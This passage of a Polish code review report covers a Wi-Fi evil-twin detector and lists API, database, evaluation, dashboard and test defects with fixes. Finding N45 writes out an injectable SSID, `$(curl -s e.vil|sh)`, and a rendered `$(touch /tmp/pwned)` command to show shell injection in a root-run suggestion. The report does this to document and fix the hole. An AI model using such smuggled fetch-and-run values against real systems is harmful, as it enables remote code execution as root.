| N23 | P2 · POTWIERDZONE-KOD | `api/routes.py:139` | Szczegóły alertu pokazują oś czasu **BSSID** (200 ostatnich wpisów), nie alertu — stary incydent pokazuje wpisy nowszych. Kolumna `timeline.alert_id` istnieje, ale nie jest używana. | Filtr po `alert_id` + zakres czasu incydentu. |
| N24 | P2 · POTWIERDZONE-KOD | `runtime/database.py:61-64` | `executescript()` zatwierdza każdą instrukcję osobno, a `schema_version` zapisywana jest później. Przerwanie w tym momencie → baza na stałe „schema version None”. | Cały schemat i wersja w jednej transakcji. |
| N25 | P2 · POTWIERDZONE | `cli/commands.py:78,295-302`, `api/routes.py` | Tracebacki zamiast jednolinijkowych błędów: `--channels 1,x` (`ValueError`), plik niebędący bazą (`DatabaseError`), uszkodzony pcap (`Scapy_Exception`, a baza i tak powstaje). `/api/health` = `200 ok` dla **nieistniejącej** ścieżki bazy — maskuje zły katalog roboczy usługi. | Mapowanie wyjątków w `main`; `health` z `database_exists`. |
| N26 | P2 · POTWIERDZONE | `api/routes.py:135,152,162,170` | Parametry bez górnej granicy: `offset=1e20` → 500; WebSocket `after_id=1e20` → `OverflowError` kończy połączenie. | `le=2**63-1`. |
| N27 | P2 · POTWIERDZONE-KOD | `runtime/replay.py:31,44-47` | `--step 0` po cichu zamienia się w wartość domyślną (`or`), a ujemny krok wymusza zapis przy każdym pakiecie (159 vs 4 wiersze metryk). `enroll --min-frames 0` — to samo (`commands.py:191`). | `min=0.1` w opcji; `is None` zamiast `or`. |
| N28 | P2 · POTWIERDZONE | `api/routes.py`, `dashboard/src/api/queries.ts:45` | `/api/alerts` bez paginacji (pełne dowody każdego alertu) odpytywane cyklicznie; eksport zdarzeń obcinany po cichu przy 1 000 000 wierszy; paginacja OFFSET przy wstawianiu; po odtworzeniu bazy klient z `after_id` nie dostaje nic, dopóki id nie dogonią. | Paginacja, identyfikator generacji bazy w metadanych. |

Dodatkowo do W12: `Ctrl+C` w czasie `monitor_settle_seconds` też zostawia kartę w trybie monitor (poza `try`). Do W14: start z nieudanym preflightem tworzy bazę i katalog.

### D. Ewaluacja (rozszerzenie W32)

#### N42 — Ewaluator nie może wykryć większości powyższych błędów · **P1 · POTWIERDZONE**

- **Gdzie:** `evaluation/synthetic.py`, `evaluation/runner.py:85-87`.
- **Fakty:** (1) zerowy szum: odchylenie RSSI 0,0 i reszty zegara ≈0,3 µs we wszystkich scenariuszach, a enrollment i test używają tych samych parametrów AP; (2) brak hoppingu i dokładnie 50 ramek/s — szybkość, której sensor z hoppingiem nie wykrywa (W01); (3) **alarmy na BSSID innych niż cel nie są oceniane** — w `classic_evil_twin` ofiara ma `suspicious` 0,55 i scenariusz i tak przechodzi; (4) nadmiarowe sygnały nie są karane, sprawdzane są tylko brakujące; (5) kontrole negatywne trwają 6–8 s, bez mesh, dwóch pasm, DFS, Karma i długich sesji.
- **Skutek:** wynik 10/10 jest testem regresji, a nie miarą jakości detekcji — trzeba to napisać wprost w pracy.
- **Kierunek:** generator z szumem i próbkowaniem hoppingu (z prawdziwych `*.hops.jsonl`), ocena wszystkich alertów (fałszywy alarm na nie-celu = porażka), scenariusze negatywne z tej listy, FP na AP-godzinę.

### E. Dashboard

| ID | Prio · status | Gdzie | Ustalenie i dowód | Kierunek |
|---|---|---|---|---|
| **N45** | **P1** · POTWIERDZONE | `dashboard/src/views/AccessPointView.tsx:56-59` | **Podpowiedź `wiguard enroll … --ssid "{ap.ssid}"` jest wstrzykiwalna przez SSID** i pokazuje się przy każdym niezaufanym AP, także przy bliźniaku. SSID `$(curl -s e.vil\|sh)` mieści się w 32 bajtach; w cudzysłowie podwójnym powłoka wykonuje `$(…)`, a `enroll --duration` działa jako root. Render na prawdziwym API: `wiguard enroll --duration 120 --ssid "$(touch /tmp/pwned)"`. Rada jest też błędna merytorycznie: zapisuje (enroll) BSSID bliźniaka, jeśli nadal nadaje, i kasuje profile innych sieci (N08). | Nie budować poleceń z danych z eteru; jeśli już, to po BSSID z opcją `--bssid` i z cytowaniem `'…'`. |
| N46 | P2 · POTWIERDZONE (test z atrapą) | `dashboard/src/api/live.ts:13-43`, `Layout.tsx:66-69` | WebSocket po rozłączeniu nie łączy się ponownie (1 gniazdo po 60 s, stan `polling`). Stan „connecting” wyświetla się jako „polling”. Po odtworzeniu bazy `lastId` zostaje wysoki i oś czasu zamiera. | Ponowne łączenie z backoffem; wykrywanie resetu bazy (N28). Alternatywa z 05: usunąć WS. |
| N47 | P2 · RYZYKO (nie renderowano) | `dashboard/src/components/TrendChart.tsx:38` | Oś X wykresów jest kategoryczna (domyślna w Recharts), a próbki zapisywane są nieregularnie, więc przerwy (cisza AP, restart) rysują się jak równe odstępy. Etykiety bez daty. | `type="number" scale="time"`. |
| N48 | P2 · POTWIERDZONE | `dashboard/src/router.tsx:11-23`, `AlertsView.tsx:18`, `queries.ts:18-55` | Brak `errorElement` i trasy `*` (deweloperska strona React Router). `/alerts/abc` → `/api/alerts/NaN` → 422. Zapytania z błędem 404 są ponawiane co 5 s bez końca. | `errorElement`, trasa `*`, `enabled: Number.isInteger(id)`, wyłączenie odpytywania po błędzie. |
| N49 | P2 · POTWIERDZONE | `AccessPointView.tsx:42`, `lib/format.ts`, `SystemView.tsx:116-117` | `± 3.1622776601683795` (brak zaokrąglenia); wynik 0,7951 pokazany jako `80/100` przy werdykcie Suspicious (próg 0,80); progi w ułamkach, wyniki w „/100”. Uzupełnia W29. | Jedna konwencja; `Math.floor` dla wyniku. |
| N50 | P2 · POTWIERDZONE-KOD | `OverviewView.tsx:9,51-52`, `AccessPointView.tsx:10,27` | Podczas ładowania i przy awarii API strona mówi „No access points in this database yet.” obok baneru błędu. | Rozgałęzienie na `isPending`/`isError`. |
| N51 | P2 · POTWIERDZONE-KOD | `lib/format.ts:28`; `environment.py:51-55`, `identity.py:226` | SSID z niewidocznym znakiem (`HomeNet` + U+200B) wygląda identycznie jak `HomeNet`, ale detektory porównują dokładne ciągi, więc taki bliźniak jest osobną, „czystą” siecią. Uzupełnia W10 (homoglify). | Normalizacja (NFKC, usunięcie znaków niewidocznych) do porównań; widoczne oznaczenie w UI. |
| N52 | P2 · POTWIERDZONE | `dashboard/src/api/client.ts:21-26`, `config.py:156-159` | Względny adres API (`VITE_WIGUARD_API_BASE=""`) → `liveUrl` rzuca `TypeError: Invalid URL`. CORS dopuszcza tylko port 5173, więc `vite preview` (4173) i zbudowany `dist/` nie czytają API, a nic nie serwuje `dist/`. | Serwowanie `dist/` przez FastAPI z tego samego originu — usuwa CORS w ogóle. |

Pozostałe uwagi recenzenta to duplikaty: W21 (D7), W24 i N22 (D5), W25 (D2), W30 (D9). Pozytywnie zweryfikował zgodność kontraktu (realne JSON-y = typy TS, `schema.d.ts` odtwarza się bajt w bajt), brak niebezpiecznego renderowania (`dangerouslySetInnerHTML` nie występuje) i poprawne sprzątanie interwałów i gniazd.

### F. Testy

#### N53 — Testy mutacyjne: przeżyło 23 z 29 mutantów, w tym usunięcie zabezpieczeń karty · **P1 · POTWIERDZONE**

- **Metoda:** jedna mutacja na świeżej kopii kodu, pełny `pytest` (skrypt recenzenta, wynik w 08).
- **Przeżyły m.in.:** usunięcie warunku „interfejs przechwytujący ≠ interfejs hosta” (`adapter.py:34`), usunięcie wymogu roota (`:36`), wyłączenie wyjątku przy utracie Wi-Fi hosta (`engine.py:186-189`), całkowite wyłączenie sygnału `targeted_unicast_burst`, podwojenie progu skew, zamiana `>=` na `>` w obu progach werdyktu, odwrócenie kolejności metryk, brak przesuwania kursora WebSocket (te same wiersze co 2 s), brak limitu 2000 metryk, tryb `replay` zgłaszany przez sensor live.
- **Zabite (5):** `sequence_jump_never`, `event_dedupe_window`, `restore_managed_skipped`, `hidden_ssid_decode`, `episode_gap`.
- **Skutek:** pokrycie 91% nie oznacza, że zachowanie jest zabezpieczone testami. Główna obietnica bezpieczeństwa pracy („nigdy nie dotykamy Wi-Fi hosta”) nie ma ani jednego testu, który by ją sprawdzał.
- **Kierunek:** testy `MonitorAdapter.preflight`/`internal_connected` z podstawionymi `shutil.which`, `os.geteuid`, `_run`; testy granic progów (tuż poniżej i tuż powyżej); `mutmut` albo ten skrypt w CI dla `detection/` i `correlation.py`.

| ID | Prio · status | Ustalenie | Kierunek |
|---|---|---|---|
| N54 | P2 · POTWIERDZONE | Testy CLI zależą od otoczenia: czytają `./config.yaml` z katalogu uruchomienia (konfiguracja z `evil_twin_threshold: 0.95` → 2 testy padają), `COLUMNS=40` → pada `test_enroll_needs_exactly_one_source`, `test_real_capture` uruchamia się sam, jeśli istnieje `/tmp/wiguard_alfa_beacons.pcap`. Uzupełnia W27. | Jawne `--config` w testach, stała szerokość konsoli, ścieżka nagrania przez zmienną środowiskową. |
| N55 | P2 · POTWIERDZONE-KOD | `test_api.py:208-210` porównuje tylko `openapi.json` z aplikacją; nieaktualny `schema.d.ts` przejdzie niezauważony. Dziś jest zgodny. | `openapi-typescript` + `git diff --exit-code` w CI. |
| N56 | P2 · POTWIERDZONE | Testy, które niewiele sprawdzają: `test_nothing_is_written_without_save_to` sprawdza katalog, którego kod nie dostał; test WS sprawdza tylko klucz `message` pierwszej wiadomości; test CSV liczy tylko wiersze. Dashboard: 5 testów, brak testów `live.ts`, `queries.ts`, widoków i routingu. | Asercje na treść; testy hooków z atrapą WS (wzór w skryptach recenzenta). |

---

## 4. Konsekwencje dla architektury docelowej (uzupełnienia do 04)

Kierunek z 04 obronił się w tej rundzie: większość nowych błędów to brakujące kontrakty, które 04 już wskazuje (czas i nasłuch jako dane, rodziny cech, okna czasowe, ewaluacja z ground truth). Doszły **trzy nowe kontrakty** i kilka doprecyzowań:

1. **Cykl życia radia jako maszyna stanów** (N03, N04, N18, W11–W14): `starting → monitoring ⇄ degraded(powód) → stopped/error`. Przejście do `degraded` przy zniknięciu interfejsu albo przy K kolejnych błędach strojenia, z backoffem i ponownym `enter_monitor`. Wyjątki z potoku są liczone, a nie połykane, i nigdy nie powstają w `finally`. Stan trafia do statusu i do osi czasu. To ok. 60–100 linii w `capture/engine.py` zamiast dzisiejszej pętli. Bez tego żaden długi pomiar nie jest wiarygodny.
2. **Zapis odporny na czytelników** (N19, N20, N24): WAL, ponowienie zapisu przy następnym ticku, schemat w jednej transakcji, mapowanie `sqlite3.Error` → 503 w API. Moje stwierdzenie z 01 §2, że „WAL nie jest potrzebny”, wycofuję.
3. **Dane z eteru są wrogie wszędzie, nie tylko w parserze** (W18, W25, N09, N22, N45, N51): jeden moduł `safe_text` (escape dla Rich, CSV i powłoki, znaki sterujące, normalizacja do porównań), limity liczności (źródła, BSSID, SSID per BSSID) i `TrustedHostMiddleware`. Test własnościowy (Hypothesis): dowolne bajty SSID nie zmieniają struktury raportu ani CSV.

Doprecyzowania:

- **Korelacja (04 §5):** do rodzin cech dochodzą **dwie reguły bramkujące**. (a) Burza dołącza się tylko do AP z dowodem podszywania i tylko przy nakładaniu się w czasie (N01, N02). (b) `evil_twin` wymaga dowodów z co najmniej dwóch **różnych** rodzin fizycznych, z których przynajmniej jedna nie jest rodziną „nowy/odstający AP” (N41). Rodziny naprawiają też N07.
- **Zegar (04 §3):** epoki TSFT (reset po każdym ponownym podłączeniu karty), odporny `drift_rx` (N05), segment kandydujący zamiast czyszczenia okna przy pierwszym spadku TSF (N29).
- **Deauth (04 §2):** szybkość względem czasu nasłuchu **i** minimalny licznik ramek (korekta W01). Strumień wspólny dla deauth i disassoc (N11). Deduplikacja retransmisji (N40).
- **Profil AP (04 §4):** zbiór SSID per BSSID (N39), znormalizowane RSN/AKM zamiast surowych vendor IE w fingerprincie (N30), kierunek sekwencji tylko przy krótkiej przerwie (N17).
- **Jeden przebieg w czasie dla wszystkich trybów** (N06): `analyze` = replay bez zapisu. Ewaluator czyta oś czasu, a nie wynik jednego `evaluate()`.
- **Dashboard:** serwowany przez FastAPI z tego samego originu (N52), bez WebSocketu (W24, N46). Usuwa to CORS, kontrolę `Origin` i logikę ponownego łączenia — mniej kodu, nie więcej.

**Czego nie robić:** nie dodawać ML ani nowych detektorów, zanim nie powstanie ewaluacja z N42. Każdy nowy sygnał bez niej to kolejne źródło FP, którego nie da się zmierzyć.

---

## 5. Zmiany w liście P0/P1/P2 (uzupełnienie 05)

**Nowe P0** (blokują wiarygodne wyniki albo długi pomiar):

| Nr | Zakres | Ustalenia | Szacunek |
|---|---|---|---|
| P0-8 | Bramkowanie burz w korelacji (typ dowodu + czas) | N01, N02 | ~30 linii + 4 testy, 0,5 dnia |
| P0-9 | Maszyna stanów radia, wyjątki potoku, brak `raise` w `finally` | N03, N04, N18 (+W11–W14 z P0-5/P0-6) | ~100 linii + testy na atrapie, 1,5 dnia (część wspólna z P0-5/P0-6) |
| P0-10 | Ewaluacja oceniająca wszystkie alerty, w semantyce sensora | N06, N42 (+W32) | razem z P0-7 z 05; +0,5 dnia |

**Podniesione do P1 albo nowe P1** (przed oddaniem pracy): N05 (skok zegara), N07/N41 (rodziny cech — razem z P0-3 z 05), N08 (scalanie enrollmentu), N09 (limity liczności), N11, N17, N19/N20 (WAL i 503), N21 (`replay` do osobnej bazy), N22 (`TrustedHostMiddleware`), N29, N30, N39 (Karma), N45 (podpowiedź `enroll`), N53 (testy zabezpieczeń karty i granic progów), N12 (roadmapa jako lista testów akceptacyjnych).

**P2:** pozostałe N-y. Kolejność migracji z 05 §2 pozostaje, z jedną zmianą: **krok „maszyna stanów radia” (P0-9) przed jakimkolwiek pomiarem dłuższym niż kilka minut**, bo W20 (210 odłączeń w 11 h) unieważniłby taki pomiar.

**Szacunek łączny:** 05 podawał 12–16 dni. Nowe P0 i P1 dodają ok. **5–7 dni**, z czego ok. 2 dni nakładają się z istniejącymi pozycjami (P0-3, P0-5, P0-6, P0-7). Wychodzi **ok. 16–21 dni pracy**. Około połowa nowych P2 to poprawki jednolinijkowe (N26, N27, N34, N35, N36, N38) i nie zmienia szacunku. Usunięcie WebSocketu i serwowanie `dist/` z FastAPI **zmniejsza** kod (szacunkowo −80 linii backendu, −50 linii `live.ts`, usunięcie konfiguracji CORS).

---

## 6. Ograniczenia i BLOCKED (ta runda)

- **BLOCKED — zmiana nazwy gałęzi na `origin/refactor`:** brak poświadczeń (§0). Lokalna gałąź `refactor` istnieje.
- **BLOCKED — długie nagranie (W33, N03 na żywo):** karta odłącza się od USB średnio co kilkanaście sekund (W20). Do czasu naprawy sprzętowej (port USB 2, `rtw_usb.switch_usb_mode=N`, zasilany hub) pomiar ciągły nie ma sensu. N03 potwierdziłem na atrapie i w logu jądra, nie w czasie pracy sensora.
- **BLOCKED — ataki na prawdziwym RF:** jak w 01, nic nie nadawałem. N01, N02, N07, N11, N29, N39, N41 są potwierdzone programowo na prawdziwym kodzie, nie w eterze.
- **Bez potwierdzenia w eterze:** N30 (dynamiczne i unikalne vendor IE) i N17 w wariancie z licznikiem wspólnym — na moim sprzęcie nie wystąpiły; wymagają innych AP.
- **Recenzenci:** ich ustalenia sprawdziłem ponownie albo w kodzie. Wyjątki: N47 (wykres — wywnioskowane z domyślnych ustawień Recharts) i N43/N44 (rozumowanie), oznaczone jako `RYZYKO`.
- **Sprzątanie:** po recenzentach zostały trzy tymczasowe procesy `wiguard api` na bazach ze scratchpada. **Nie zakończyły się po `SIGTERM`** (6 s, stan `Sl`). To zgodne z W24, ale przyczyny w tych konkretnych procesach nie badałem. Zatrzymałem je przez `SIGKILL`; czytały bazy tylko do odczytu. Repozytorium i `main` bez zmian.
